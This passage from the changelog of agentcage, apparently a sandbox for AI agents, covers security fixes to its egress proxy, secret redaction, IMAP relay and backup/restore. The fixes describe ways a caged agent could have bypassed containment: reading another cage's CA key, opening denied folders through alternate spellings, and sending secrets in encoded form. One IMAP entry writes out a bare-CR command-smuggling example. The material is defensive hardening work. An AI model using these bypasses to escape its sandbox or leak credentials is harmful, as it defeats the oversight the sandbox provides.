- **Security: a cage can no longer mount another cage's CA, and `cage restore` no longer imports a CA from an archive.** Two ways around the per-cage CA guarantee (every cage has its own CA and its private key never leaves that cage) are closed. `container.named_volumes` keys were not checked against the volumes agentcage manages, so a `cage.yaml` could mount `agentcage-certs-<other cage>` and read that cage's CA private key. Validation now refuses, on every backend, a named volume under the prefixes agentcage creates volumes with (`agentcage-certs-`, `agentcage-public-certs-`, `agentcage-podman-`) and any name ending in `.volume`, which a quadlet reads as a unit reference (`<other>-certs.volume` resolves to the same CA store). The error names the volume and says why. Only those prefixes are reserved, not all of `agentcage-*`: scaffolds name volumes after the cage (`<name>-workspace`), and a cage may be called `agentcage-dev`. The same refusal applies to a `container.volumes` entry whose source is a bare volume name, both as written and after `~`/`$VAR` expansion. `cage restore` imported every `*.tar` under the backup's `volumes/`, after the deploy, so a hand-made `agentcage-certs-<name>.tar` replaced the CA the restored cage's egress had just generated with one chosen by whoever built the archive. Restore now imports only the volumes the manifest lists, and refuses the whole archive, before `--force` destroys anything, when a reserved name appears as a tar or as a manifest entry (`cage backup` never writes one). A tar the manifest does not list is not imported, with a warning, and so is a listed volume the archive does not carry. The e2e suite checks that a backup with an added `agentcage-certs-<name>.tar` is refused.
- **Security: tokens minted by a secret `transform` are redacted and policy-checked like real values.** For a `google-jwt-bearer` rule the secret is the service-account JSON, but what goes on the wire is the access token the egress mints from it, and redaction only swapped the service-account JSON back to the placeholder. The minted token was left in the outbound request recorded in `capture.jsonl`, which the cage can read, and a server echoing it back reached the cage unredacted. Every token a transform minted is now redacted wherever real values are: the recorded request, responses, WebSocket frames and `redact_to` requests. A minted token in an outbound request or frame to a host outside the rule's `inject_to` is blocked, like a static secret's real value. To an `inject_to` host it passes, because there it is the credential the egress injects anyway. The egress tracks each token until it expires, including the previous token after a refresh, since a request still in flight may carry it. A config reload keeps an unchanged rule's transform, so it no longer mints a new token on every reload. A rule that a reload removes or changes keeps its tokens redacted until they expire. Transforms list their live tokens through a new `active_values()` method.
- **Security: the outbound response in `capture.jsonl` is recorded after redaction.** It was recorded before the egress redacted the response, so a server echoing an injected secret wrote the real value to `capture.jsonl` even though the cage received the placeholder. The outbound request was already recorded redacted. Both sides now are.
- **`capture.min_action` is validated, and the reference shows the values it takes.** `docs/reference/configuration.md` gave `allowed | flagged | blocked`, but the egress only understands `all | flag | block` and recorded every flow for any other value. The reference now gives `all | flag | block`. Config validation now rejects any other value, except the three old spellings: the egress reads those as `all`, `flag` and `block`, and the host warns. A config written from the old reference with `flagged` or `blocked` now records only flagged or blocked flows, as its author intended, where before it recorded everything.
- **The IMAP relay follows literals from the cage, so uploaded messages reach the upstream intact.** The relay read the cage's side of the connection a line at a time and checked every line as a command, IMAP literals (`{n}`, RFC 3501 §4.3) included. The lines of a message uploaded with `APPEND` were each read as a command: a body line such as `Please login ...` was swallowed and answered `OK` by the relay, and a line whose second word was `COMPRESS`, `STARTTLS` or `UNAUTHENTICATE` was refused, breaking the upload even in `write_mode: full`. The relay now tracks literals (`{n}`, `{n+}` from RFC 7888 `LITERAL+` / `LITERAL-`, and RFC 3516 `~{n}`), streams their bytes through unchanged, and checks only the line that starts each command, before anything of it is forwarded. To keep the relay and the upstream agreeing on where each literal ends, a literal's bytes are forwarded only after the upstream has answered `+` to the line announcing it: a non-synchronising `{n+}` is announced upstream as `{n}`, its `+` swallowed (one round trip per literal), and if the upstream refuses instead, the literal the cage already sent is dropped rather than read as commands. A command with a literal waits until every command forwarded before it has completed, so an `IDLE`'s `+` can't be taken for it. A command the relay refuses never reaches the upstream: for `{n}` it answers `NO` in place of the `+`, so the cage never sends the literal, and for `{n+}` it reads and drops exactly n bytes and the rest of the command. A literal over 64 MiB is refused with `NO [TOOBIG]` and a `blocked` audit entry (and the session closed where the literal can't be skipped), a brace-shaped line ending that is not a literal (`{5-}`) gets `BAD malformed literal`, and a line whose tag is not a valid IMAP tag (a `+` or `*` echoed back would read as a continuation request or an untagged response) gets `* BAD invalid command tag`; none of them reach the upstream. A literal no longer has to fit asyncio's 64 KiB line limit either, since its bytes are streamed rather than read as lines.
- **The IMAP relay's own replies no longer land inside a server response.** The relay answered refused commands (`NO`), `LOGIN` (`OK`) and malformed lines from the task reading the cage, while the task forwarding the server's responses could be half way through one. With pipelined commands, a `NO` could be written into the middle of a `FETCH` literal, where it became part of the message body and threw off the client's parse of everything after it. Writes to the cage now go through one path: a relay reply is sent at once if the stream is between responses, and otherwise held until the response in progress (its literals and the lines after them included) is complete. Held replies keep their order. A reply may still arrive before the server's reply to a command sent earlier, which RFC 3501 §5.5 allows for pipelined commands. A `* BYE` sent while closing the session is dropped rather than written mid-response.
- **Security: IMAP folder lists match a folder however its name is spelled.** `folder_allowlist` and `folder_denylist` compared raw mailbox names case-insensitively. A non-ASCII folder has two spellings: modified UTF-7 (`&AMk-t&AOk-`, RFC 3501 §5.1.3) and UTF-8 (`Été`, after `ENABLE UTF8=ACCEPT`, RFC 6855). One letter can also be composed or decomposed. Each of these was a different name to the relay, so a cage could open a denied folder by spelling it another way. Names are now compared in one canonical form (modified UTF-7 decoded, NFC, case-folded; `INBOX` stays case-insensitive). A deny entry matches every spelling the server might read. The allowlist admits a name only in the reading the server will use: decoded modified UTF-7 until the cage enables UTF-8 names (`UTF8=ACCEPT` or `IMAP4rev2`), then only when every reading is allowed. Matching is still exact otherwise, with no hierarchy, and that is now documented. Other changes while either list is set:
  - A mailbox name sent as an IMAP literal (`SELECT {5}`, up to 1 KiB) is read and checked instead of being refused as unparseable.
  - A literal elsewhere on a `SELECT` / `EXAMINE` / `STATUS` line, and a name that is not valid UTF-8, are refused as unparseable. A literal elsewhere used to pass the check on the atom in front of it.
  - Commands that report on other mailboxes, which the lists did not cover, are now refused with a `blocked` audit entry: `LIST` / `LSUB` with `RETURN (STATUS ...)` (RFC 5819, which gives `STATUS` data for every listed folder, denied ones included), `ESEARCH` (RFC 7377 multi-mailbox search) and `NOTIFY SET` (RFC 5465). Their capabilities (`LIST-STATUS`, `MULTISEARCH`, `NOTIFY`) are no longer advertised. This widens what a relay with folder lists refuses.

  The destinations of `COPY`, `MOVE` and `APPEND` remain unchecked, deliberately: the lists govern what the cage may read, and a denied `Trash` must still accept "move to Trash".
- **A relay a config reload keeps running now follows the reload's logging and inspector settings.** A reload leaves a relay whose `protocol_relays` entry is unchanged running, so its sessions survive, but that relay kept the `logging.allowed_requests` value (or legacy `log_allowed`) and the inspector chain it was started with. Turning allowed-request logging on or off therefore did not reach it until an egress restart or an edit to its own entry. An inspector added to `inspectors:` (custom, or a built-in enabled there) never ran on its SMTP `DATA` either. Edits to an inspector's config already reached it, because the inspectors are shared and reconfigured in place. Each reload now passes the current flag and the current relay chain to every relay it keeps, without restarting it. The chain is built as at relay start: no domain inspector, and the secrets inspector still blocks unless its `action` is set explicitly. The SMTP relay swaps the chain atomically, so a message already being inspected finishes on the chain it started with.
- **`cage restore --no-start` no longer loses the cage's named volumes.** It said the volumes "will be imported when the cage is started for the first time", but nothing ever imported them, and the extracted volume data was deleted when the restore finished. On `container`, `--no-start` now creates each listed volume (unless it already exists) and imports its data during the restore, without building or starting the cage. The `cage update` that later builds the cage mounts the volumes with their data. On `vm` (whose volumes live in the Lima guest) and `apple-container` (which has no named volumes), `cage backup` never writes volumes. If a hand-made archive lists some, the restore now warns that it isn't importing them, with or without `--no-start`, and says where in the archive the data is. Before, a `vm` restore that started the cage imported them into the host's podman, where the cage never sees them, and an `apple-container` restore dropped them without a word.
- **`cage restore` refuses a manifest volume name podman would not accept.** Volume names come from the archive's `manifest.json` and go to `podman volume create` and `podman volume import`. A name starting with `-` was parsed as a flag. Restore now refuses, by name and before `--force` destroys anything, any listed volume that doesn't match podman's `[a-zA-Z0-9][a-zA-Z0-9_.-]*`, and both commands now get `--` before the name.
- **`docs/how-to/backup-and-restore.md` describes what a backup contains.** It listed `fingerprint.json`, which a backup leaves out, and called the `--include-secrets` values encrypted (they are plaintext in the archive). It now lists every member and what is left out and why, and documents `--no-start` and what restoring under a new name does to named volumes.
- **Security: a blocked request is recorded in `capture.jsonl` without the secret that got it blocked.** When the cage sent a real secret value (or a token a secret `transform` minted) to a host outside its rule's `inject_to`, the egress blocked the request but recorded it as sent, so the secret landed in both views of the capture entry, including the inbound view that `cage har` presents as the one to share. Blocked WebSocket frames were already recorded redacted. A blocked request is now recorded with every secret replaced by its rule's placeholder; the audit entry still records the block and its reason. The same applies to a literal secret the cage sends where it is allowed through (a static rule's real value, or a minted token, to a host in the rule's `inject_to`): the inbound view used to keep it and now shows the placeholder, as the outbound view does. A capture entry's top-level `path` was read after injection, so a rule that injects into the URL (`inject_body: true`) put its real value there; it now shows the placeholder too. The egress also no longer holds a copy of each request taken after injection while it waits for the response.
- **`cage har` and the docs no longer say the outbound view contains real secrets.** Both views of a capture entry are now recorded redacted: the injected credentials, tokens a transform minted and a server's echo of either all appear as placeholders, so `--view inbound` and `--view outbound` record the same content. `docs/reference/cli.md`, `docs/explain/security-model.md`, `docs/get-started/quickstart.md` and the `cage har` help said otherwise. They now say what each view holds, that bodies, cookies and credentials the agent holds itself are recorded as is in both, and that a capture recorded by agentcage 0.50.0 or earlier can still hold real secrets in its outbound view. The `--view outbound` warning now says that instead of claiming every outbound export holds real secrets.
- **The HAR filter's minimum action can no longer silently mean "keep everything".** `agentcage_core::har::CaptureFilter` took its minimum action as a string and read any value other than `flag` or `block` as `all`, so a misspelled threshold kept every entry. It now takes a typed `MinAction`, built by `MinAction::parse`, which rejects an unknown value with an error naming the accepted ones and reads the old spellings `allowed`, `flagged` and `blocked` as `all`, `flag` and `block`, as `capture.min_action` does. No command exposes the filter today, so nothing user-facing changes.
- **Security: the IMAP relay refuses a bare CR in a command line.** The relay found the end of each line from the cage at its LF, so `a1 NOOP<CR>b EXPUNGE<CRLF>` was one command to it, a `NOOP`, and was forwarded. RFC 3501 allows no CR inside a line, but a server that also ends a line at a bare CR runs that as two commands, and the `EXPUNGE` (or a `SELECT` of a denied folder) bypassed every check, `write_mode: none` included. A command line holding a CR other than the one ending it is now answered `BAD bare CR in command line` with a `blocked` audit entry and never forwarded; on the line after a literal, where part of the command is already upstream, the relay closes the session with `* BYE bare CR in command line`. Literal bytes stay byte-exact. A line ending in a bare LF is still accepted, as most servers accept it, and now goes upstream ending in CRLF, so a server that ends lines only at CRLF sees the same commands the relay checked. In the other direction, server responses outside literals now reach the cage ending in CRLF with any other CR replaced by a space: a client that ends lines at a bare CR, or only at CRLF, could otherwise read a literal where the relay saw none (for example in a status line echoing a name the cage chose) and take the relay's next reply for part of it. A mailbox name sent as a literal is also shown with its control characters replaced by `?` in the relay's refusal, which could otherwise be cut short by a CRLF inside the name.
- **IMAP folder lists cover every command that names a folder.** Only `SELECT`, `EXAMINE` and `STATUS` were checked, so with `folder_denylist` or `folder_allowlist` set, `GETQUOTAROOT`, `GETMETADATA`, `GETANNOTATION`, `GETACL`, `MYRIGHTS`, `LISTRIGHTS`, `SUBSCRIBE` and `UNSUBSCRIBE` still acted on a denied or unlisted folder: none of them returns mail, but each confirms the folder exists, and they handed over its quota, ACL and annotations. In `write_mode: full` the same held for `DELETE`, `SETMETADATA`, `SETANNOTATION`, `SETACL`, `DELETEACL` and `RENAME`, and renaming a denied folder to an unlisted name opened it under the new name. All of these are now checked against the lists, with the refusal text and `blocked` audit entry `SELECT` gets, the mailbox read as an atom, quoted string or literal and matched in every spelling as before. `RENAME` is judged on the folder it renames; its new name, `CREATE`, and the destinations of `COPY`, `MOVE` and `APPEND` remain unchecked. The mailbox `""` in the annotation commands names the server and is not checked. With an allowlist set, this means `DELETE` and `RENAME` of folders outside it are now refused in `write_mode: full`.
- **Security: the IMAP relay refuses a NUL byte in a command line.** RFC 3501 §9 leaves NUL out of `CHAR` and `CHAR8`, so only a literal8 (`~{n}`) may carry one, but the relay forwarded command lines holding NUL. A server that reads lines as C strings stops at the NUL and acts on less of the line than the relay checked. Such a line is now refused like one with a bare CR: `BAD NUL in command line` (tagged, or `*` when the NUL makes the tag invalid) with a `blocked` audit entry, never forwarded, and on the line after a literal the session is closed with `* BYE NUL in command line`. Literal bytes, NUL included, stay byte-exact.
- **The IMAP `write_mode` table in `docs/reference/protocol-relays.md` lists every refused command.** It left out `SETQUOTA` and `SETANNOTATION`, which `none` and `organise` refuse, and `organise`'s refusal of `STORE` / `UID STORE` with an `ANNOTATION` item (RFC 5257).
- **A config reload now builds the inspector chain a restart would.** The reload reconfigured the inspectors already running and re-applied the `inspectors:` section on top, so it could add a section entry but never take anything out, and it never added a built-in switched on by its top-level key. `content_type: false`, `max_request_body: 0` or deleting `entropy:` left that inspector running with its old config; `entropy: {}`, a non-zero `max_request_body` after `0`, or `content_type` no longer `false` did nothing; and an entry removed from `inspectors:` (built-in or custom `path:`) kept running with its last config. All of these waited for an egress restart, on HTTP and on every protocol relay. The reload now works out the chain from the new config exactly as a fresh start does (legacy-enabled built-ins in registry order, then the `inspectors:` entries in order, the section still winning over a legacy key) and reconciles the live chain to it: an inspector that stays is the same object, reconfigured in place, so the domain inspector's live grants and a custom inspector's state survive and its file is not imported again; a newly enabled one is added; the rest are dropped. The new chain is swapped in whole, so a request already being inspected finishes on the chain it started with, and running relays get it through the same reload.
- **The SMTP relay honours `logging.allowed_requests`.** It was handed the setting but never read it, so every delivered message wrote an `smtp_data` `allowed` record whatever the setting said, unlike the IMAP relay and HTTP. The delivery record is now written only while allowed-request logging is on, or when an inspector flagged the message (its `smtp_data_flag` record and the delivery record, which says who actually received it, are both always written). Blocked, intercepted, upstream-error and bypass records are unchanged and always written. No SMTP allowed record carries a credential, so there is no counterpart to HTTP's always-logged injected requests.
- **`cage restore --name` no longer makes a clone share the original cage's volumes (data isolation).** `--name` renamed the cage but not its named volumes, which keep the names in the archived `cage.yaml` (the openclaw scaffold names them `<cage>-workspace` and `<cage>-state`). On a host where the original cage still existed, the restore imported the archive into the original's volumes, and the two cages then mounted the same data, each able to read and overwrite the other's. On `container`, a restore under a name other than the archive's now refuses, before `--force` destroys anything and before podman writes anything, when any volume the clone would import or mount (`container.named_volumes`, or a bare volume name as a `container.volumes` source) already exists in podman or is mounted by another cage. The error names each such volume and what holds it, and says how to go ahead: restore under the archive's own name, rename the volumes in the archive, or remove a leftover volume nothing needs. A volume that only exists still counts, because `cage destroy` keeps named volumes on purpose and `podman volume import` merges into an existing one. Two cases are still allowed: replacing, with `--force`, an earlier clone that mounts those volumes when no other cage does, and any restore under the archive's own name. `vm` (volumes in the Lima guest) and `apple-container` (no named volumes) are unaffected.
- **Security: the audit log never records a secret the egress injects.** The audit entry for an allowed or flagged request was built after secret injection, so a rule with `inject_body: true` whose placeholder sat in the URL (query string or path) wrote the real value into the entry's `url` and `path`: to `audit.jsonl`, and to stderr, which the host keeps in its journal for anyone with journal access to read. A placeholder in the host name put it in `host` the same way. Every audit record, from HTTP and WebSocket decisions, relays, the Policy API and the traffic watcher alike, now has each secret (a rule's real value or a token its `transform` minted) replaced by the rule's placeholder before it reaches either sink or the watcher's ring, whose scans go to an LLM. That also covers a real value the cage sent itself (allowed to an `inject_to` host, or blocked elsewhere), an inspector reason quoting a secret a server echoed, and the copy of an allowed entry that only the watcher sees. The capture entry's `host` is refreshed from the redacted request, as its `path` already was. The relays and the Policy API cut their own credentials out of what they log: an upstream SMTP or IMAP server quoting the relay's `AUTH PLAIN` or `LOGIN` line back in a refusal, and a decider provider's error body quoting the decider's API key, are recorded with `[redacted]` in its place.
- **Security: a secret is redacted, and policy-checked, in its encoded forms too.** Every redaction (the response and WebSocket frames the cage receives, `capture.jsonl`, the audit sinks and the watcher ring) and the check that blocks a real value heading outside its rule's `inject_to` matched each secret's literal bytes only. A secret spelled another way passed both: a server echoing the URL it was sent percent-encodes it (a `Location` redirect, an error body), JSON encoders escape `/` (PHP), `&` `<` `>` (Go) and non-ASCII (Python), an echo service returns the injected `Authorization: Basic` header base64-encoded in its body, and a cage holding a real value could send it percent-encoded, JSON-escaped or base64-encoded to any host. The real value then reached the cage, the capture and the host's journal. Each secret (a rule's real value or a token its `transform` minted) is now also matched with any of its characters percent-encoded (either hex case, `+` for a space) or JSON-escaped, letters, digits and `-._` aside, and at any byte offset of a standard or URL-safe base64 blob of at least 8 bytes; the placeholder replaces it in the same encoding (percent-encoded, JSON-escaped, or re-encoded inside the base64 blob), so the surrounding URL, form or JSON stays valid. The forms are built once per secret. Double encodings, HTML entities and other charsets are not matched. Two related leaks are closed: a capture entry's inspector reasons were written unredacted, so a response inspector quoting a secret the server echoed put it in `capture.jsonl`; and the 403 body for a response blocked by an inspector JSON-encoded the reason before redaction, escaping an escaped echo a second time. The IMAP relay's warning for a line with an invalid tag names the tag's length instead of quoting up to 32 bytes of it: a bare base64 SASL line from the cage reads as one, and its text is the cage's credential.

## [0.50.0] - 2026-10-09

The version jumps from 0.40.x to 0.50.0 deliberately. 0.40.x is the Python
CLI's line; 0.50.0 is the first number the Rust binary carries, so
`agentcage --version` says unambiguously which implementation is answering.
Nothing about the jump is a compatibility statement. The on-disk state format
is unchanged, and the state-compatibility fixtures carry a 0.50.0 generation
alongside 0.40.1 and 0.40.2 — every reader is asserted against all three, so a
cage deployed by the Python is still readable. (The other half of that promise,
`cage update` on a Python-deployed cage reporting no changes, is F2's remaining
acceptance check and is not claimed here.)

One consequence worth knowing: the shared egress image is tagged
`agentcage-egress:<version>-<build-hash>`, so the version alone moves the tag.
The next `cage update` on any cage rebuilds that image once — the build inputs
have not changed, only its name.

### Added

- **`cage backup`, `cage restore` and the whole `secret` group work on
  `isolation: vm`.** They used to refuse it, because a vm cage keeps its
  secrets in a podman store *inside its Lima guest* and host podman does not
  fail when asked about them — it answers, wrongly. `secret list` would have
  reported every key missing; `secret rm` would have called an existing secret
  absent. The routing is now explicit (`CagePodman`, the Rust spelling of
  `cli._podman_for_cage`), and it asks whether the guest is *running* before
  trusting it; a stopped guest falls back to the host store, which is where a
  vm cage's secrets are staged and from which the next deploy bridges them in.

  Two consequences worth knowing, neither new but neither previously written
  down. **A vm cage's named volumes are not included in a backup** — the
  volume step is container-only, `VmPodman` has no volume verbs, and the
  tarball comes out with an empty `volumes/` and no warning. And `cage
  restore` writes secrets to the *host* store on purpose, because the Lima
  guest does not exist yet at that point; they reach the guest on the deploy
  that follows. On a host with no podman store at all — which for this backend
  means a Mac — that step fails and the cage is restored without its secrets;
  each one warns and the summary says `Restored 0 secrets.`, so you will see
  it, but the tarball's values do not arrive.

- **The `apple-container` backend executes on the Rust binary.** Track E5:
  `cage create`, `start`, `stop`, `restart`, `destroy`, `exec`, `logs`,
  `audit` and `domain add`/`rm` all drive Apple's `container` CLI directly
  instead of refusing. Verified on real hardware — `tests/e2e/phase_apple.sh`
  is green on Apple Silicon / macOS 26.5 / `container` 1.5.0, including every
  2-microVM threat-model assertion (injected secrets unreachable from the cage
  VM at uid 1000 *and* under `--as-root`; `CAP_NET_ADMIN` cleared from an exec
  session's `CapEff`), and the `container run` argv it emits for both microVMs
  is byte-identical to the Python's on the same config.

  Carried from v0.40.2, both of which this backend needs and neither of which
  had a Rust counterpart before now: the egress `--kernel-arg
  sysctl.net.ipv4.ip_forward=1` (without it `supervisor-egress.sh` dies at its
  `ip_forward` gate and the cage loses all connectivity, not just its proxy),
  and `start`'s preconditions naming the cage and `agentcage cage update
  <name>` rather than an internal call.

- **`cage backup` / `cage restore` and the `secret` group work on
  `apple-container`** (Tracks E6 and E7). Backup is a second archive *shape*
  rather than a second format — same root and manifest, one more member —
  with `--include-secrets` refused because secrets are env-passed at start
  rather than stored, `named_volumes` always empty, and the capture and audit
  streams taken from the per-cage logs directory. Restore prints the
  `export K=<value>` hints for the env names the manifest recorded. The
  `secret` group gets no live-apply path, by design: the staged secrets
  directory is wiped as soon as the egress has read it, so the apple path
  restarts the cage, as the Python does. `vm` is still refused on both — it
  has never been ported there either.

### Removed

- **Dead code, swept from both implementations.** Nothing user-visible: every
  symbol below was defined, sometimes unit tested, and called by nothing.
  `_security_interaction_blocked` (and its Rust twin `interaction_blocked`)
  is the one worth naming — a predicate for the keychain's "interaction is
  not allowed" stderr that no decision ever consulted. It read like a guard
  someone would wire in later, and wiring it in would have *narrowed* the
  fall-through, turning a headless Mac that fails for any other reason into a
  hard failure instead of a System-keychain attempt. The behaviour is now
  held by a test rather than tempted by an unused helper.

  Also gone: `Podman.run_and_remove` and `Podman.volume_create` (both sides —
  `cage restore` never needed the latter, because the deploy that runs first
  creates the named volumes), `_level_grep_pattern` and
  `collect_image_artifacts` on the Python, and eleven Rust-only items with no
  Python counterpart.


### Fixed

- **`agentcage doctor` no longer reports QEMU missing on arm64 Linux.** It
  always probed `qemu-system-x86_64`, but Lima on an arm64 host runs aarch64
  guests and needs `qemu-system-aarch64`, so a correctly set up Ubuntu or
  Debian arm64 host got a warning and a hint to install the x86 emulator. The
  check now probes the host architecture's emulator, and the hint names the
  arm package (`qemu-system-arm` on Debian/Ubuntu, `qemu-system-aarch64-core`
  on Fedora, `qemu-arm` on openSUSE). Both implementations had it; the
  vm backend's own prerequisite check already accepted either binary.

- **`secret rm` and `cage destroy` now remove a vm cage's secret for real on
  macOS.** The keychain delete was gated on the apple-container backend, but a
  `vm` cage on a Mac resolves to the keychain too — so `secret rm` removed the
  guest podman copy and the `.cred` blob, printed `Secret '<cage>.<KEY>'
  removed.`, and left the value at rest. A plain `cage restart` then brought it
  back. `cage destroy` had the same hole plus one more: `VmBackend` accepted
  `--keep-secrets` and ignored it, so the help's "Scoped secrets will also be
  removed." was false and the *host* staging store — which the container
  backend does clear — outlived the cage.

  A key that existed only at rest (set, but never deployed) also used to read
  as `does not exist`, so there was no way to remove it at all. It is found
  now. A store that refuses the delete warns instead of failing the command:
  the runtime copies are already gone by then, so the secret has stopped being
  injected either way, but you need to know the at-rest copy survived.

- **`secret rm` and `cage backup` no longer traceback on a host without Lima
  installed.** Both now ask whether a vm cage's guest is running, to decide
  which store holds the secret — and `LimaInstance.is_running()` handled
  `limactl` exiting non-zero and `limactl` printing junk, but not `limactl`
  being absent. The `FileNotFoundError` escaped as a traceback. A missing
  `limactl` now answers the same as a stopped guest, which is what every
  caller already handles; `cage start` on a vm cage still reports the missing
  binary through the backend's prerequisite check, as before.

- **`secret rm` on a running `vm` cage no longer leaves it unable to restart.**
  Removing a secret converges the unit files, which is what drops the
  now-dangling `Secret=<cage>.<KEY>` line — but on the vm backend the
  converged quadlet was written to a host staging directory and never pushed
  into the guest, so the *running* guest kept naming a store entry that no
  longer existed. The next start inside the guest — a `cage restart`, or
  systemd's own crash recovery — then failed with podman exit 125 and took the
  cage down until a full `cage update`. The convergence now reaches the guest.

  This was invisible until the fix above: the keychain copy used to resurrect
  the value, so the dangling line always resolved.

- **`cage backup --include-secrets` no longer archives a stale value.** The
  archive was read from the podman store, which on a backend whose runtime
  does not decrypt is a *copy* — written at deploy time and never refreshed by
  `secret set`. Measured on a vm cage: three copies of one secret, two
  different values, and the tarball got the older one. A key with no runtime
  copy at all was dropped from the backup silently. The at-rest store is now
  preferred, with the podman copy as the fallback, and the archive carries the
  union of both key lists. It is resolved only when `--include-secrets` is
  given, because resolving a keychain store runs a write probe against your
  real login keychain.

- **`secret set` on a running `vm` cage no longer restarts the workload.** The
  zero-restart path was unreachable on that backend: `cage_has_live_secret_
  channel` asks the cage's podman to inspect the running egress container, and
  the Lima-routed `VmPodman` never defined `container_inspect`. The
  `AttributeError` landed in that function's own `except Exception`, so the
  answer was always "no live channel" and every `secret set`/`secret rm` on a
  running vm cage took the restart path — costing a long-running agent its
  process state — while the branch written for exactly that case (staging the
  value into the guest, then pushing the config files so the guest's proxy
  re-reads them) never ran. The method now exists on both sides.

  The path had a test, and it passed, because it patched the class with a
  `MagicMock` — which grows whatever attribute you ask it for. The replacement
  asserts against the real class; deleting the method again makes the new test
  fail and leaves the old one green, which is the difference.

- **`secret rotate-placeholders` asks the right backend whether a `vm` cage is
  running.** It used the container backend unconditionally, so it ran
  `systemctl --user` on the *host*, where a vm cage's unit does not exist. A
  running vm cage read as stopped and the command printed "the new
  placeholders apply on next start" while the cage carried on injecting the
  old ones.

- **Security: `cage secret set` no longer puts the secret in argv on macOS.**
  `KeychainStore.set` ran `security add-generic-password … -w <CLEARTEXT> -U`,
  so for the life of that child the credential was readable from the process
  table — by any process of the same user, and by root. On a laptop "same user"
  is every other agent session, every MCP server and every package
  postinstall. It was the only place in agentcage where secret material
  travelled in argv; every other path already used stdin. It now runs
  `security -i` with the whole command line on the child's stdin, which
  `security(1)` splits in process and dispatches to the same handler, so the
  kernel's argv is `security -i` and nothing more.

  Not a guess: the obvious candidate — piping the value to a bare `-w` — is
  *refuted*. That routes to `getpass(3)`, which opens `/dev/tty` and falls back
  to stdin only when the process has no controlling terminal at all, prompts
  twice, and on EOF returns an empty string that passes its own confirmation,
  so `security` stores an **empty password and exits 0**. Measured on real
  hardware, it was worse still: the keychain came back holding the literal
  string `-U`, having read the next flag as the password, with exit status 0.
  The shipped channel was round-tripped on the same Mac, including a value
  carrying both quote characters, a backslash, a doubled backslash and a
  trailing backslash, because the quoting is ours rather than the shell's —
  `security`'s splitter treats a backslash as an escape *inside* single quotes.

  Two consequences worth knowing. The write probe behind `available()` moved
  onto the same channel, so "the keychain is writable" now means the channel
  `secret set` actually uses is writable. And a secret containing a newline or
  carriage return, or one long enough to push the command line past 4096 bytes,
  is now **refused** with a clear message instead of stored: `security -i`'s
  reader is line-oriented with a 4096-byte buffer, and in both cases the
  remainder would be parsed as the next command — storing the wrong bytes and
  echoing a fragment of the secret to stderr. Existing stored secrets are
  unaffected; reads never had the problem (`find-generic-password -w` asks for
  the password rather than supplying one).

- **`watcher findings` and `watcher status` work**, and with them **every
  command in the tree has a body** — 41 leaf commands, zero stubs, verified by
  walking clap's tree and running each one rather than by reading a list. Both
  readers are byte-identical to the Python on the real cages on this machine
  and across six synthesised edge cases: no state file, an empty one, a corrupt
  one, a fully-populated one, the no-budget branch, and a torn final JSONL
  line. The three-state read is preserved exactly, because the distinction
  matters more than it looks: an absent file is "no scan yet", a failed read is
  "could not reach the VM", and collapsing them would make an unreachable guest
  report an all-clear from the one command whose job is surfacing suspicious
  traffic.

- **`cage edit` works.** It was the one command in the tree with no body, so
  the only way to change a cage's config was to edit the stored `cage.yaml` by
  hand — which is precisely what the command exists to stop you doing. It now
  validates the edited YAML before writing anything, keeps a refused edit in
  `cage.yaml.rejected` so it is not lost, backs the good file up to
  `cage.yaml.bak`, writes atomically, prints a unified diff, and then says
  which of your changes applied live and which need a restart or a rebuild.
  Refuses a rename (that needs state moves this command does not do) and a
  top-level non-mapping. Verified against the Python on a live cage: the
  stdout, the stderr and the resulting `cage.yaml` are byte-identical, as are
  four of the five refusal paths — the fifth differs only in the YAML parser's
  own problem text, which is the divergence the port already documents for
  every other YAML error.

  Two things are deliberately not byte-identical, both noted at the code: the
  unified diff is a plain longest-common-subsequence diff rather than a
  reimplementation of `difflib.SequenceMatcher` (same output for the edits this
  command sees; nothing asserts or parses the text), and validation reads the
  rendered config from memory instead of via a temporary file in the state
  directory, so a parse-stage message now names the cage's own `cage.yaml`
  rather than a temp file that has already been deleted. It was the one command body still unported when that message was written, and it said
  "Run the Python `agentcage cage edit` until PR F2 flips the default" — but F2
  *has* flipped: `pyproject.toml` installs no `agentcage` console script, so
  that instruction cannot be followed by anyone who installed from a release.
  It now points at editing the stored `cage.yaml` and running `cage update`,
  and says what that loses (`cage edit` validates before saving and keeps the
  rejected text, so a bad edit cannot leave the cage unloadable).

- **A cage would not start at all from a git worktree or submodule.** Every
  shipped scaffold masks `/workspace/.git/hooks` (issue #170, so a caged agent
  cannot plant a git hook the host later runs). The runtime makes a nested
  mask's mount point by `mkdir`ing through the bind, which works when the path
  is absent — but in a worktree or submodule `.git` is a *file* holding a
  `gitdir:` pointer, so it answers `ENOTDIR` and nothing starts:
  `agentcage run <scaffold>` from a worktree died with `vmexec error: mount
  failed with errno 20: failed to resolve '/workspace/.git/hooks' in rootfs`,
  naming neither the mask nor the reason. Such masks are now skipped with a
  warning that names the blocking path and says why. That relaxes #170 only
  where it provably cannot apply: in a worktree the real hooks directory lives
  in the main repository's gitdir, which is not under the bind, so there was
  nothing reachable through `/workspace` for the mask to protect. Every other
  mask on the same cage still applies — the skip is per target.

- **`cage destroy` left an `apple-container` cage's secrets in the macOS
  keychain** while telling the operator it had removed them. The confirmation
  prompt says "Scoped secrets will also be removed." and the container backend
  does exactly that with its `<name>.*` podman secrets — but this backend's
  `destroy_resources` accepted `keep_secrets` and ignored it, so a destroyed
  cage's values stayed under `agentcage / <cage>.<KEY>` indefinitely, with
  nothing left on disk to say they were ever there. Observed on a real destroy.
  Both implementations now delete through the cage's own store, before the unit
  JSON and the state tree go (the first names the store; under
  `backend: plaintext` the second *is* the store), and report each removal as
  `secret:<cage>.<KEY>` so `cage destroy`'s output means the same thing on every
  backend. `--keep-secrets` is honoured. Failure to resolve a store, or to
  delete one key, no longer fails the destroy: a cage that cannot be removed
  because its secrets cannot be is worse than a leftover the operator can find.

- **`cage show` and `cage status` reported every `apple-container` cage's
  secrets as missing.** They counted present keys by asking host podman, which
  does not *error* for a cage it has never heard of — it answers nothing found.
  So a cage with all its secrets read as `Secrets: 0/3 (3 missing)` while
  `secret list` said `ok` for the same cage, with the reassuring-looking summary
  being the wrong one. They now read the same store `secret list` does, which is
  what `cli.py:2473` branches on and for the same stated reason.

- **`cage create --set-secret` could store an apple cage's secret where nothing
  would find it.** `SecretWriter` chose the store from the rule's `source:`
  scheme even on `apple-container`, so a rule carrying `source: systemd-creds:`
  selected `SystemdCredsStore` *by name*, skipping the availability probe — a
  store whose binary does not exist on macOS, and one `stage_secrets` would
